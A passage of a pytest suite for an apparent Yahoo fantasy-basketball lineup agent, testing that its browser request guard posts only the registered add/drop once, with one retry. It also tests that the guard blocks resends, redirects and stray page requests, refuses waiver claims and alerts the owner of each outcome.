        request = _FakeRequest(ADD_POST_URL, "POST", post_data=body, headers=FORM_HEADERS)
        self.granted.append((self.session._armed_add_drop, self.session._loading_add_drop))
        route = _FakeRoute()
        self.session._on_route(route, request)
        if route.calls == ["fallback"]:
            self.posts.append(body)
        else:
            self.aborted = True
        return None

    @contextmanager
    def expect_navigation(self, wait_until):
        self.aborted = False
        nav = SimpleNamespace(value=None)
        yield nav
        nav.value = "response"

    def _load(self, url, navigate):
        navigate()
        if self.aborted:
            raise FetchFailed("roto", "navigation blocked by guard")
        if self.load_error is not None:
            raise self.load_error
        return 200, self._page_result(url, "<p>after the POST</p>")


FORM_HEADERS = {"content-type": "application/x-www-form-urlencoded"}

# The roster: alert keys of a save of ADD for DROP on DEC_3: one per save and outcome.
SAVE_KEY = f"roster:2902:{DEC_3}:{ADD}:{DROP}"
SAVED_KEY, NOT_SAVED_KEY = f"{SAVE_KEY}:saved", f"{SAVE_KEY}:not-saved"
UNCONFIRMED_KEY = f"{SAVE_KEY}:unconfirmed"


def add_session(mode="live", account="roto", blocks=None):
    def on_block(method, url, reason, alarming):
        if blocks is not None:
            blocks.append((method, url, reason, alarming))

    return BrowserSession(account, ROTO_OWN, FAST, on_block, adds_mode=mode)


def submit(session, drop=DROP, alerts=None):
    session.expect_add_drop("2902", ADD, drop)
    sink = alerts if alerts is not None else []
    return session.submit_add_drop("2902", "5", DEC_3, alert=lambda k, t, b: sink.append((k, t, b)))


def test_add_drop_saved_when_the_team_page_shows_the_add_and_not_the_drop():
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, result.problem) == (True, 1, None)
    [body] = yahoo.posts
    assert parse_qs(body) == {
        "stage": ["2"],
        "crumb": ["X"],
        "stat1": ["P"],
        "stat2": ["P"],
        "apid": [ADD],
        "dpid": [DROP],
    }
    assert yahoo.reads == [
        f"add 2902 {ADD}",
        f"team {BASE}/nba/2902/5?date=2026-12-03&stat1=K",
    ]
    assert [label for label, _ in result.pages] == ["add_page", "response", "team"]
    [(key, title, body)] = alerts
    assert key == SAVED_KEY and title == "Roster changed"
    assert "Jalen Williams" in body and "Damian Lillard" in body
    assert session._armed_add_drop is None and session._registered is None


def test_add_drop_rejected_twice_is_sent_twice_then_a_roster_alert():
    session = add_session()
    yahoo = FakeYahoo(session)  # the team page never changes
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (False, 2)
    assert len(yahoo.posts) == 2  # one retry, no third POST
    assert [r.split()[0] for r in yahoo.reads] == ["add", "team", "add", "team"]
    assert "did not keep" in result.problem
    [(key, title, _)] = alerts
    assert (key, title) == (NOT_SAVED_KEY, "Add/drop not saved")


def test_add_drop_kept_on_the_retry_is_saved():
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 2, 2)
    assert [k for k, _, _ in alerts] == [SAVED_KEY]


CLAIM_HTML = ADD_HTML.replace(">Add Free Agent<", ">Add Player via Waivers<")
# The heading is read inside the form: a free-agent header before the form must not
# vouch for a claim heading inside it, nor stand in for a missing one.
_FA_BEFORE_FORM = '<div id="add-drop-player-content"><h2 class="F-page-header">Add Free Agent</h2>'
FA_OUTSIDE_CLAIM_INSIDE = CLAIM_HTML.replace(
    '<div id="add-drop-player-content">', _FA_BEFORE_FORM, 1
)
FA_OUTSIDE_ONLY = ADD_HTML.replace('class="F-page-header"', 'class="other"').replace(
    '<div id="add-drop-player-content">', _FA_BEFORE_FORM, 1
)
DROP_BOX = f'<input type="checkbox" name="dpid" value="{DROP}" id="checkbox-{DROP}">'


@pytest.mark.parametrize(
    ("page", "why"),
    [
        (ADD_HTML.replace(DROP_BOX, DROP_BOX[:-1] + " disabled>"), "won't let Damian Lillard"),
        (ADD_HTML.replace(DROP_BOX, ""), "won't let Damian Lillard"),
        (
            ADD_HTML.replace(f'data-ys-playerid="{DROP}"', 'data-ys-playerid="99"').replace(
                DROP_BOX, DROP_BOX.replace(DROP, "99")
            ),
            "not offered",
        ),
        (ADD_HTML.replace('id="add-drop-players-form"', 'id="x"'), "could not read"),
        (ADD_HTML.replace("/nba/2902/5/addplayer", "/nba/2902/6/addplayer"), "not team 2902/5"),
        (ADD_HTML.replace('name="crumb"', 'name="bid"'), "unexpected fields"),
        (ADD_HTML.replace('value="10278"', f'value="{ADD}"', 1), "could not read"),
        # a waiver claim's page (synthetic edit of the sanitized add-page fixture): the
        # agent never claims, whatever the form would post
        (CLAIM_HTML, "not a free-agent add"),
        (FA_OUTSIDE_CLAIM_INSIDE, "not a free-agent add"),
        (FA_OUTSIDE_ONLY, "could not read the add page"),
    ],
    ids=[
        *("disabled", "no-box", "not-offered", "unreadable", "other-team", "odd-field"),
        *("odd-box", "waiver-claim", "fa-outside-claim-inside", "fa-outside-only"),
    ],
)
def test_add_drop_refused_on_the_add_page_sends_nothing(page, why):
    session = add_session()
    yahoo = FakeYahoo(session, add_pages=[page])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, yahoo.posts) == (False, 0, [])
    assert why in result.problem
    assert yahoo.reads == [f"add 2902 {ADD}"]  # no team read: nothing to check
    assert alerts == []


def test_add_form_problem_checks_the_add_and_the_roster():
    claim = parse_add_form(CLAIM_HTML)
    assert "not a free-agent add" in add_form_problem(
        claim, "2902", "5", AddDrop("2902", ADD, DROP)
    )
    form = parse_add_form(ADD_HTML)
    pair = AddDrop("2902", ADD, DROP)
    assert add_form_problem(form, "2902", "5", pair) is None
    assert "not 6703" in add_form_problem(form, "2902", "5", AddDrop("2902", "6703", DROP))
    on_roster = dataclasses.replace(
        form,
        drop_options=(*form.drop_options, dataclasses.replace(form.drop_options[0], yahoo_id=ADD)),
    )
    assert "already on the roster" in add_form_problem(on_roster, "2902", "5", pair)
    assert add_form_problem(form, "2902", "5", AddDrop("2902", ADD, None)) is None


@pytest.mark.parametrize("mode", ["off", "shadow"])
def test_add_drop_outside_live_mode_is_refused_by_the_guard(mode):
    blocks: list = []
    session = add_session(mode, blocks=blocks)
    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML])
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, yahoo.posts) == (False, 0, [])
    assert "guard refused" in result.problem
    assert yahoo.reads == [f"add 2902 {ADD}"]  # one try: nothing left, nothing to retry
    [(method, url, reason, alarming)] = blocks
    assert (method, url, alarming) == ("POST", ADD_POST_URL, True)  # a guard: alert
    assert "adds mode" in reason
    assert alerts == []
    assert session._armed_add_drop is None


def test_add_drop_form_that_would_send_something_else_is_not_sent():
    session = add_session()
    extra = [*_form_data(ADD_HTML, DROP), ["claim", "1"]]
    yahoo = FakeYahoo(session, outgoing=extra)
    result = submit(session)
    assert (result.posts, yahoo.posts) == (0, [])
    assert "does not match" in result.problem


def test_add_drop_form_the_page_refuses_to_tick_is_not_sent():
    session = add_session()
    yahoo = FakeYahoo(session, set_error=PlaywrightError("no enabled drop box"))
    result = submit(session)
    assert (result.posts, yahoo.posts) == (0, [])
    assert "no enabled drop box" in result.problem


def test_add_drop_post_that_failed_after_leaving_is_checked_on_the_team_page():
    session = add_session()
    yahoo = FakeYahoo(
        session, team_pages=[KEPT_HTML], load_error=FetchFailed("roto", "unsafe redirect")
    )
    result = submit(session)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 1, 1)
    assert [label for label, _ in result.pages] == ["add_page", "team"]


@pytest.mark.parametrize(
    "kwargs",
    [
        {"read_error": FetchFailed("roto", 503)},  # the re-read fails
        {"read_error": NeedsLogin("roto", "redirected to login")},
        {"load_error": PageBudgetExceeded("roto")},  # after the POST left
        {"load_error": NeedsLogin("roto", "redirected to login")},
        {"add_errors": {2: NeedsLogin("roto", "redirected to login")}},  # the retry's read
        {"add_errors": {2: PageBudgetExceeded("roto")}, "team_pages": [ROSTER_HTML]},
    ],
    ids=["reread-503", "reread-login", "post-budget", "post-login", "retry-login", "retry-budget"],
)
def test_add_drop_unconfirmed_on_any_error_once_a_post_left(kwargs):
    session = add_session()
    yahoo = FakeYahoo(session, **kwargs)
    alerts: list = []
    with pytest.raises(AddDropUnconfirmed) as info:
        submit(session, alerts=alerts)
    assert info.value.posts == len(yahoo.posts) == 1
    assert info.value.pair == AddDrop("2902", ADD, DROP)
    assert "not confirmed" in str(info.value)
    # every page read on the way goes with it, for the owner's record
    assert [label for label, _ in info.value.pages][:1] == ["add_page"]
    [(key, title, body)] = alerts
    assert (key, title) == (UNCONFIRMED_KEY, "Add/drop not confirmed")
    assert "Check the roster" in body and "Damian Lillard" in body


@pytest.mark.parametrize("reason", ["unsafe redirect", "navigation blocked by guard"])
@pytest.mark.parametrize("unsafe_on", [1, 2], ids=["first-post", "retry-post"])
def test_an_unsafe_redirect_on_the_add_drop_post_stops_and_is_named(unsafe_on, reason):
    """From the verifier's repro (PR #36 pass 1): a POST whose response chain held a hop
    the guard never saw ("unsafe redirect") is never sent again, its reason stays the
    result's problem, and a guard: alert names it beside the roster: outcome."""
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML])
    real_load = yahoo._load

    def load(url, navigate):
        status, page = real_load(url, navigate)
        if len(yahoo.posts) == unsafe_on:
            raise FetchFailed("roto", reason)
        return status, page

    session._load = load
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (False, unsafe_on, unsafe_on)
    assert reason in result.problem
    keys = [k for k, _, _ in alerts]
    assert keys == ["guard:roto", NOT_SAVED_KEY]
    guard_body = alerts[0][2]
    assert "redirect" in guard_body and "not sent again" in guard_body
    assert reason in alerts[1][2] and reason in guard_body


BEACON_URL = f"{BASE}/beacon"
WIDGET_URL = f"{BASE}/sports_ms/_rcv/remote?ctrl=Stream"
RESET = FetchFailed("roto", "navigation error: net::ERR_CONNECTION_RESET")


def route_post(session, url, *, navigation=True, kind="document", body=None):
    """A POST of the page through the session's route hook."""
    request = SimpleNamespace(
        url=url,
        method="POST",
        resource_type=kind,
        post_data=body if body is not None else ADD_DROP_BODY,
        headers=FORM_HEADERS,
        frame=_FakeFrame(),
        is_navigation_request=lambda: navigation,
    )
    route = _FakeRoute()
    session._on_route(route, request)
    assert route.calls != ["fallback"]  # refused


def pause_in(session, event):
    """A request of the page through the session's own hop guard."""
    cdp = _FakeCdp()
    session._on_paused(cdp, "MAIN", event)
    assert cdp.methods == [FAIL]  # refused


# The add/drop POST sent again while its load runs: never resent, a guard: alert.
RESENDS = {
    "307-308-hop": lambda s: pause_in(s, {**add_drop_post(), "redirectedRequestId": "r1"}),
    "second-post-route-hook": lambda s: route_post(s, ADD_POST_URL),
    "second-post-hop-guard": lambda s: pause_in(s, add_drop_post(network_id="n9")),
    "encoded-action": lambda s: route_post(s, ADD_POST_URL.replace("addplayer", "add%70layer")),
    "307-308-hop-elsewhere": lambda s: pause_in(s, paused(f"{BASE}/nba/2902/5", "POST")),
    "unreadable-url": lambda s: route_post(s, "https://[basketball/nba/2902/5/x"),
    "unreadable-event": lambda s: pause_in(s, {"requestId": "r9", "networkId": "n9"}),
}
# Anything else the guard refuses meanwhile: reported as ever, no resend (V14).
ROUTINE = {
    "widget-xhr-route-hook": lambda s: route_post(s, WIDGET_URL, navigation=False, kind="xhr"),
    "widget-xhr-hop-guard": lambda s: pause_in(
        s, first_request(WIDGET_URL, "POST", body="x", kind="XHR")
    ),
    "beacon-unrouted": lambda s: pause_in(s, paused(BEACON_URL, "POST", hop=False, kind="Ping")),
    "other-host": lambda s: route_post(
        s, "https://analytics.example.com/collect", navigation=False, kind="xhr"
    ),
    "read-hop": lambda s: pause_in(s, paused("https://ads.example.com/px", "GET", kind="Image")),
}


def refusing_while_posting(session, yahoo, refuse, on_post=1):
    """While POST number ``on_post`` loads, the page sends ``refuse``'s request."""
    submit_form = yahoo.evaluate

    def evaluate(script, arg=None):
        out = submit_form(script, arg)
        if script == SUBMIT_JS and len(yahoo.posts) == on_post:
            assert session._loading_add_drop is not None
            refuse(session)
        return out

    yahoo.evaluate = evaluate


@pytest.mark.parametrize("refuse", list(RESENDS.values()), ids=list(RESENDS))
def test_the_add_drop_post_refused_again_while_it_loads_stops_any_resend(refuse):
    """Guard review (PR #36): the add/drop POST sent again and refused while it loads (a
    307 / 308 hop of it, another POST to the form's action) stops the save whatever error
    the load then ends with, with a guard: alert, and it is never resent."""
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML], load_error=RESET)
    refusing_while_posting(session, yahoo, refuse)
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (False, 1, 1)
    assert [k for k, _, _ in alerts] == ["guard:roto", NOT_SAVED_KEY]
    assert "ERR_CONNECTION_RESET" in alerts[0][2] and "not sent again" in alerts[0][2]


@pytest.mark.parametrize("refuse", list(ROUTINE.values()), ids=list(ROUTINE))
def test_a_routine_request_refused_while_the_add_drop_loads_is_no_resend(refuse):
    """Verifier V14 (PR #36 pass 4): Yahoo's widget POSTs, beacons and other hosts'
    requests refused while the add/drop POST loads are reported as ever, never taken for
    the POST sent again: no guard: alert, and the one retry still goes."""
    session = add_session()
    blocks: list = []
    session._on_block = lambda *b: blocks.append(b)
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, KEPT_HTML])
    refusing_while_posting(session, yahoo, refuse)
    real_load = yahoo._load

    def load(url, navigate):
        status, page = real_load(url, navigate)
        if len(yahoo.posts) == 1:
            raise RESET
        return status, page

    session._load = load
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 2, 2)
    assert [k for k, _, _ in alerts] == [SAVED_KEY]
    assert len(blocks) == 1  # reported through the guard's own path


def test_only_a_resend_during_the_add_drop_load_marks_the_save():
    # The mark belongs to the add/drop POST's load: the same request refused at any other
    # time (no add/drop loading) marks nothing.
    session = add_session()
    for refuse in RESENDS.values():
        refuse(session)
    assert session._refused_post_in_load is False


def test_a_post_refused_in_one_save_never_stops_the_next_saves_retry():
    """Verifier V11 (PR #36 pass 3): a POST refused during one save's load marks that save
    only. The next save on the same session (a live pass saving in a second league) keeps
    its one retry after an ordinary load error, with no guard: alert."""
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[KEPT_HTML])
    refusing_while_posting(session, yahoo, RESENDS["307-308-hop"])
    first: list = []
    assert submit(session, alerts=first).saved
    assert [k for k, _, _ in first] == [SAVED_KEY]

    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, KEPT_HTML], load_error=RESET)
    second: list = []
    result = submit(session, alerts=second)
    assert (result.saved, result.posts, len(yahoo.posts)) == (True, 2, 2)
    assert [k for k, _, _ in second] == [SAVED_KEY]


def test_a_post_refused_in_one_attempt_never_marks_the_retry():
    # Within one save: the first POST's load saw a refused beacon and loaded; Yahoo did
    # not keep it; the retry's ordinary load error is no redirect.
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, ROSTER_HTML])
    refusing_while_posting(session, yahoo, RESENDS["second-post-route-hook"])
    real_load = yahoo._load

    def load(url, navigate):
        status, page = real_load(url, navigate)
        if len(yahoo.posts) == 2:
            raise RESET
        return status, page

    session._load = load
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.posts, len(yahoo.posts)) == (2, 2)
    assert [k for k, _, _ in alerts] == [NOT_SAVED_KEY]
    assert result.problem.endswith("after 2 tries")


@pytest.mark.parametrize(
    "kwargs",
    [
        {"team_pages": [KEPT_HTML]},  # saved
        {"team_pages": [ROSTER_HTML]},  # not kept twice
        {"read_error": FetchFailed("roto", 503)},  # unconfirmed
        {"load_error": FetchFailed("roto", "unsafe redirect")},  # the redirect stop
        {"add_errors": {1: FetchFailed("roto", 503)}},  # failed before any POST
    ],
    ids=["saved", "not-kept", "unconfirmed", "redirected", "not-sent"],
)
def test_every_grant_of_a_save_ends_with_it(kwargs):
    """The registration, the POST's arming and its load-long grant live for one save:
    however it ends, the session holds none of them, and a POST of the same pair is then
    refused by the route hook and the page's hop guard alike."""
    session = add_session()
    FakeYahoo(session, **kwargs)
    with suppress(AddDropUnconfirmed, FetchFailed):
        submit(session)
    assert session._registered is None
    assert (session._armed_add_drop, session._loading_add_drop) == (None, None)
    route = _FakeRoute()
    body = ADD_DROP_BODY
    session._on_route(
        route, _FakeRequest(ADD_POST_URL, "POST", post_data=body, headers=FORM_HEADERS)
    )
    assert route.calls != ["fallback"]
    methods, _, _ = pause(add_drop_post(network_id="later"), session=session)
    assert methods == [FAIL]


def test_the_roster_key_names_the_save_and_its_outcome():
    base = session_mod.roster_key(PAIR, DEC_3, "saved")
    assert base == f"roster:2902:{DEC_3}:{ADD}:{DROP}:saved"
    others = [
        session_mod.roster_key(AddDrop("2903", ADD, DROP), DEC_3, "saved"),  # league
        session_mod.roster_key(PAIR, date(2026, 12, 4), "saved"),  # day
        session_mod.roster_key(AddDrop("2902", "6703", DROP), DEC_3, "saved"),  # add
        session_mod.roster_key(AddDrop("2902", ADD, "5013"), DEC_3, "saved"),  # drop
        session_mod.roster_key(AddDrop("2902", ADD, None), DEC_3, "saved"),  # no drop
        session_mod.roster_key(PAIR, DEC_3, "not-saved"),  # outcome
    ]
    assert len({base, *others}) == 7
    assert others[4].endswith(":none:saved")


def test_each_save_alerts_on_its_own_key_so_no_outcome_is_held_back(tmp_path):
    """Verifier V10 (PR #36 pass 3): the alert throttle (one per key in six hours) must
    never hold back another save's outcome. Through the real Alerts: two outcomes of
    one league in one night both notify; only the very same alert repeated is held."""
    from lineups_agent.notify import Alerts
    from lineups_agent.state import StateStore

    store = StateStore(tmp_path / "state.sqlite3")
    shown: list[str] = []
    alerts = Alerts(store, notifier=lambda title, body: shown.append(title))
    at = datetime(2026, 12, 3, 2, 0, tzinfo=UTC)

    def save(**kwargs):
        session = add_session()
        FakeYahoo(session, **kwargs)
        session.expect_add_drop("2902", ADD, DROP)
        with suppress(AddDropUnconfirmed):
            session.submit_add_drop(
                "2902", "5", DEC_3, alert=lambda k, t, b: alerts.alert(k, t, b, at)
            )

    save(team_pages=[ROSTER_HTML])  # not kept twice
    save(read_error=FetchFailed("roto", "timeout"))  # unconfirmed, an hour later
    save(team_pages=[KEPT_HTML])  # kept
    assert shown == ["Add/drop not saved", "Add/drop not confirmed", "Roster changed"]
    alerts.alert(NOT_SAVED_KEY, "Add/drop not saved", "again", at)  # the same alert again
    assert len(shown) == 3
    store.close()


def test_a_blocked_read_while_the_add_drop_loaded_still_allows_the_one_retry():
    # An ad or a read the guard refused is no re-POST: the rejected save goes once more.
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, ROSTER_HTML])
    real_load = yahoo._load

    def load(url, navigate):
        status, page = real_load(url, navigate)
        session._report_block("GET", "https://ads.example.com/x", "foreign host")
        raise FetchFailed("roto", "navigation error: net::ERR_FAILED")

    session._load = load
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.posts, len(yahoo.posts)) == (2, 2)
    assert [k for k, _, _ in alerts] == [NOT_SAVED_KEY]


def test_a_post_the_hop_guard_let_on_counts_as_gone_even_unseen_by_the_route():
    """Guard review (PR #36): a POST only the hop guard saw is a POST that left: the save
    is unconfirmed (it counts), never "not sent"; one POST seen by both counts once."""
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[ROSTER_HTML, ROSTER_HTML])
    real_load = yahoo._load
    on_route = session._on_route

    def load(url, navigate):
        if url != ADD_POST_URL:
            return real_load(url, navigate)
        session._posts_let_on += 1  # the hop guard let it on; the route hook never saw it
        session._on_route = lambda route, request: None
        try:
            navigate()
        finally:
            session._on_route = on_route
        raise FetchFailed("roto", "navigation error: net::ERR_FAILED")

    session._load = load
    result = submit(session)
    assert (result.saved, result.posts, session._posts_out) == (False, 2, 0)
    assert "Yahoo did not keep" in result.problem  # sent (twice), never "not sent"
    session._posts_out = 2  # the same POSTs, also seen by the route hook: still two
    assert session._posts_left() == 2


def test_the_hop_guard_counts_the_add_drop_post_it_lets_on_and_nothing_else():
    session = armed_roto()
    pause(add_drop_post(), session=session)
    assert session._posts_let_on == 1
    pause(add_drop_post(network_id="n3"), session=armed_roto(armed=None))
    browser_wide = armed_roto(armed=None, loading=PAIR)
    browser_pause(add_drop_post(), session=browser_wide)
    assert browser_wide._posts_let_on == 0  # the page's session counts it
    assert session._posts_let_on == 1


@pytest.mark.parametrize(
    ("method", "url"),
    [
        ("POST", "https://basketball.fantasysports.yahoo.com/nba/2902/5/addplayer"),
        ("GET", "https://basketball.fantasysports.yahoo.com/nba/2902/5/dropplayer?dpid=1"),
    ],
    ids=["re-posted", "denied-target"],
)
def test_a_redirect_hop_the_guard_would_refuse_is_the_unsafe_redirect(method, url):
    """The reason submit_add_drop stops on: a hop after the routed request that is not
    a read, or a read the guard denies."""
    first = SimpleNamespace(url=TEAM_URL, method="POST", redirected_from=None)
    response = SimpleNamespace(
        request=SimpleNamespace(url=url, method=method, redirected_from=first)
    )
    with pytest.raises(FetchFailed) as info:
        add_session()._check_redirects(response)
    assert info.value.status_or_reason == UNSAFE_REDIRECT


def test_an_unsafe_redirect_on_a_kept_add_drop_is_saved_and_still_named():
    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML], load_error=FetchFailed("roto", "unsafe redirect"))
    alerts: list = []
    result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (True, 1)
    assert [k for k, _, _ in alerts] == ["guard:roto", SAVED_KEY]


def test_a_failing_alert_sink_never_hides_the_outcome():
    def broken(key, title, body):
        raise RuntimeError("store locked")

    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML])
    session.expect_add_drop("2902", ADD, DROP)
    assert session.submit_add_drop("2902", "5", DEC_3, alert=broken).saved
    session = add_session()
    FakeYahoo(session, read_error=FetchFailed("roto", 503))
    session.expect_add_drop("2902", ADD, DROP)
    with pytest.raises(AddDropUnconfirmed):
        session.submit_add_drop("2902", "5", DEC_3, alert=broken)


def test_add_drop_error_before_any_post_is_raised_as_it_is():
    session = add_session()
    yahoo = FakeYahoo(session, add_errors={1: NeedsLogin("roto", "redirected to login")})
    alerts: list = []
    with pytest.raises(NeedsLogin):
        submit(session, alerts=alerts)
    assert (yahoo.posts, alerts) == ([], [])


@pytest.mark.parametrize(
    "after",
    [
        ROSTER_HTML.replace(
            "</tbody>",
            f'<tr><td><a class="name" data-ys-playerid="{ADD}">J</a></td></tr></tbody>',
            1,
        ),  # added, but the drop is still there
        ROSTER_HTML.replace(f'data-ys-playerid="{DROP}"', 'data-ys-playerid="1"'),  # dropped only
    ],
    ids=["drop-still-there", "add-missing"],
)
def test_add_drop_holds_only_with_the_add_in_and_the_drop_out(after):
    session = add_session()
    yahoo = FakeYahoo(session, team_pages=[after])
    result = submit(session)
    assert (result.saved, result.posts, len(yahoo.posts)) == (False, 2, 2)


def test_add_without_a_drop_posts_no_dpid():
    session = add_session()
    added = ROSTER_HTML.replace(
        "</tbody>", f'<tr><td><a class="name" data-ys-playerid="{ADD}">J</a></td></tr></tbody>', 1
    )
    yahoo = FakeYahoo(session, team_pages=[added])
    result = submit(session, drop=None)
    assert result.saved
    [body] = yahoo.posts
    assert "dpid" not in parse_qs(body) and parse_qs(body)["apid"] == [ADD]


def test_submit_add_drop_needs_a_registration_for_that_league_and_an_own_team():
    session = add_session()
    FakeYahoo(session, team_pages=[KEPT_HTML])
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)
    session.expect_add_drop("2903", ADD, DROP)
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)
    session.expect_add_drop("2902", ADD, DROP)
    with pytest.raises(ValueError, match="not an own team"):
        session.submit_add_drop("2902", "6", DEC_3, alert=lambda *a: None)
    # Each registration is used up by one submit, whatever happened.
    with pytest.raises(ValueError, match="no add/drop registered"):
        session.submit_add_drop("2902", "5", DEC_3, alert=lambda *a: None)


@pytest.mark.parametrize(
    ("league", "add", "drop", "match"),
    [
        ("2902", "06702", DROP, "Yahoo ids"),
        ("2902", ADD, "", "Yahoo ids"),
        ("29a", ADD, DROP, "Yahoo ids"),
        ("2902", ADD, ADD, "both"),
    ],
)
def test_expect_add_drop_refuses_bad_ids(league, add, drop, match):
    with pytest.raises(ValueError, match=match):
        add_session().expect_add_drop(league, add, drop)


def test_expect_add_drop_refuses_the_h2h_account():
    with pytest.raises(ValueError, match="h2h account never adds"):
        add_session(account="h2h").expect_add_drop("2902", ADD, DROP)


# -- the add/drop save in a real Chrome --------------------------------------------

ADD_URL = f"{BASE}/nba/2902/addplayer?apid={ADD}"
VERIFY_URL = f"{BASE}/nba/2902/5?date=2026-12-03&stat1=K"


def open_add_session(stub, proxy, blocks=None, mode="live"):
    session = open_session(stub, proxy, blocks, account="roto", adds_mode=mode)
    session.set_own_teams(ROTO_OWN)
    return session


def tls_posts() -> list[str]:
    """The POSTs that reached the real TLS origin."""
    return [line for line in LocalProxy.seen if line.startswith("TLS POST")]


ONE_POST = [f"TLS POST {ADD_POST_URL}"]


@pytest.mark.browser
def test_browser_add_drop_posts_the_registered_pair_once_and_checks_the_roster(home, proxy):
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): html("<p>done</p>"),
            VERIFY_URL: html(KEPT_HTML),
        },
        real=True,
    )
    blocks: list = []
    alerts: list = []
    with open_add_session(stub, proxy, blocks) as session:
        result = submit(session, alerts=alerts)
    assert (result.saved, result.posts) == (True, 1)
    assert tls_posts() == ONE_POST  # past the hop guard, the route hook and browser-wide
    [(url, body, headers)] = stub.posts
    assert url == ADD_POST_URL
    assert headers["content-type"].startswith("application/x-www-form-urlencoded")
    assert parse_qs(body) == {
        "stage": ["2"],
        "crumb": ["X"],
        "stat1": ["P"],
        "stat2": ["P"],
        "apid": [ADD],
        "dpid": [DROP],
    }
    assert [s for s in stub.seen if "/nba/2902" in s] == [
        f"GET {ADD_URL}",
        f"POST {ADD_POST_URL}",
        f"GET {VERIFY_URL}",
    ]
    assert not any(b[0] == "POST" for b in blocks)
    assert [k for k, _, _ in alerts] == [SAVED_KEY]
    assert (session._armed_add_drop, session._loading_add_drop) == (None, None)


@pytest.mark.browser
def test_browser_add_drop_rejected_twice_sends_two_posts(home, proxy):
    stub = Stub(
        {
            ADD_URL: html(ADD_HTML),
            ("POST", ADD_POST_URL): html("<p>error</p>"),
            VERIFY_URL: html(ROSTER_HTML),
        },
        real=True,
    )
    alerts: list = []
    with open_add_session(stub, proxy) as session:
        result = submit(session, alerts=alerts)
    assert (result.saved, result.posts, len(stub.posts)) == (False, 2, 2)
    assert tls_posts() == ONE_POST * 2  # one per registration's attempt
    assert [k for k, _, _ in alerts] == [NOT_SAVED_KEY]


@pytest.mark.browser
@pytest.mark.parametrize("mode", ["shadow", "off"])
def test_browser_add_drop_outside_live_never_leaves(home, proxy, mode):
    stub = Stub({ADD_URL: html(ADD_HTML), ("POST", ADD_POST_URL): html("<p>done</p>")}, real=True)
    blocks: list = []
    with open_add_session(stub, proxy, blocks, mode=mode) as session:
        result = submit(session)
    assert (result.saved, result.posts, stub.posts, tls_posts()) == (False, 0, [], [])
    assert "guard refused" in result.problem
    assert [b[:2] for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL)]


@pytest.mark.browser
def test_browser_add_drop_not_droppable_sends_nothing(home, proxy):
    page = ADD_HTML.replace(DROP_BOX, DROP_BOX[:-1] + " disabled>")
    stub = Stub({ADD_URL: html(page), ("POST", ADD_POST_URL): html("<p>done</p>")}, real=True)
    with open_add_session(stub, proxy) as session:
        result = submit(session)
    assert (result.saved, result.posts, stub.posts, tls_posts()) == (False, 0, [], [])
    assert "won't let" in result.problem


@pytest.mark.browser
def test_browser_an_unregistered_add_drop_post_never_leaves(home, proxy):
    # Live, the add page just read, but nothing registered: the page's own form,
    # submitted, is denied before it leaves.
    stub = Stub({ADD_URL: html(ADD_HTML), ("POST", ADD_POST_URL): html("<p>done</p>")}, real=True)
    blocks: list = []
    with open_add_session(stub, proxy, blocks) as session:
        session.fetch_add_page("2902", ADD)
        session._run_script(f"document.querySelector('{ADD_FORM}').submit()")
        pump_until(session, lambda: any(b[0] == "POST" for b in blocks))
    assert (stub.posts, tls_posts()) == ([], [])
    assert [b[:2] for b in blocks if b[0] == "POST"] == [("POST", ADD_POST_URL)]


FRAME_URL = f"{BASE}/nba/2902/frame"
FRAME_HTML = (
    "<!doctype html><html><body>"
    "<form method='post' action='/nba/2902/5/addplayer'>"
    + "".join(
        f"<input type='hidden' name='{k}' value='{v}'>"
        for k, v in parse_qs(ADD_DROP_BODY, keep_blank_values=True).items()
        for v in v
    )
    + "</form></body></html>"
)
# A page script's own sends of the registered pair, while the guard is armed for the
# form's POST: each goes out first, then (after the guard has judged it) the form.
SENDS_FIRST = {
    "iframe": (
        f"const frame = document.querySelector(\"iframe[src='{FRAME_URL}']\");"
        " for (let i = 0; i < 100 && !frame.contentDocument?.forms[0]; i++)"
        " await new Promise((r) => setTimeout(r, 50));"
        " frame.contentDocument.forms[0].submit();"
    ),
    "keepalive": (
        f"fetch('{ADD_POST_URL}', {{method: 'POST', keepalive: true, body: '{ADD_DROP_BODY}',"
        " headers: {'Content-Type': 'application/x-www-form-urlencoded'}}).catch(() => {});"
    ),
    "beacon": (
        f"navigator.sendBeacon('{ADD_POST_URL}', new Blob(['{ADD_DROP_BODY}'],"
        " {type: 'application/x-www-form-urlencoded'}));"
    ),
}


DENIED_SEND = {
